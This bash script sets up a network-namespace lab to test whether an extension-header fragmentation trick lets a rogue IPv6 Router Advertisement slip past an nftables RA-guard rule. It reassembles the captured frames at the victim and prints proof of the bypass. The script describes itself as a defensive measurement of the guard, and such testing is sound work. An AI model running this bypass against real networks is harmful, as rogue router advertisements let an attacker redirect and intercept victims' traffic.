#!/usr/bin/env bash
# Evidence that the ehfrag bypass delivers a FULLY-FORMED rogue RA to the victim port
# (not just stray fragments): with the RA-guard ON, capture at the victim and reassemble.
# Defensive measurement of guard efficacy. Isolated lab (netns) only.
set -u
BR=brlab; VNS=victim; ANS=attacker; VV=v-vic; VA=v-att; PV=p-vic; PA=p-att
SR=/root/send_ra.py
cleanup(){ ip netns del $VNS 2>/dev/null; ip netns del $ANS 2>/dev/null
           nft delete table bridge raguard 2>/dev/null; ip link del $BR 2>/dev/null; }
trap cleanup EXIT; cleanup
ip link add $BR type bridge; ip link set $BR up
ip netns add $VNS; ip netns add $ANS
ip link add $VV type veth peer name $PV; ip link add $VA type veth peer name $PA
ip link set $PV netns $VNS; ip link set $PA netns $ANS
ip link set $VV master $BR up; ip link set $VA master $BR up
ip netns exec $VNS ip link set lo up; ip netns exec $VNS ip link set $PV up
ip netns exec $ANS ip link set lo up; ip netns exec $ANS ip link set $PA up
sleep 1
nft -f - <<NFT
table bridge raguard {
  chain c { type filter hook forward priority -200; policy accept;
    iifname "$VA" icmpv6 type 134 counter drop
  }
}
NFT
ip netns exec $VNS timeout 6 tcpdump -i $PV -w /root/ehfrag.pcap -U ip6 2>/dev/null &
sleep 1
ip netns exec $ANS python3 $SR --iface $PA --variant ehfrag --count 1 >/dev/null 2>&1
sleep 2
echo "=== guard counter (0 => the guard never matched = bypass) ==="
nft list chain bridge raguard c | grep -o 'counter packets [0-9]*'
echo "=== reassemble the frames that reached the victim ==="
python3 - <<'PY'
from scapy.all import rdpcap, defragment6, ICMPv6ND_RA, ICMPv6NDOptPrefixInfo
pkts = rdpcap("/root/ehfrag.pcap")
print("frames captured at victim port:", len(pkts))
for p in defragment6(pkts):
    if p.haslayer(ICMPv6ND_RA):
        pref = p[ICMPv6NDOptPrefixInfo].prefix if p.haslayer(ICMPv6NDOptPrefixInfo) else "?"
        print(f"PROOF: a complete rogue RA was delivered past the guard — "
              f"ICMPv6 type 134, rogue prefix {pref}, router lifetime "
              f"{p[ICMPv6ND_RA].routerlifetime}")
        break
else:
    print("no complete RA reassembled")
PY
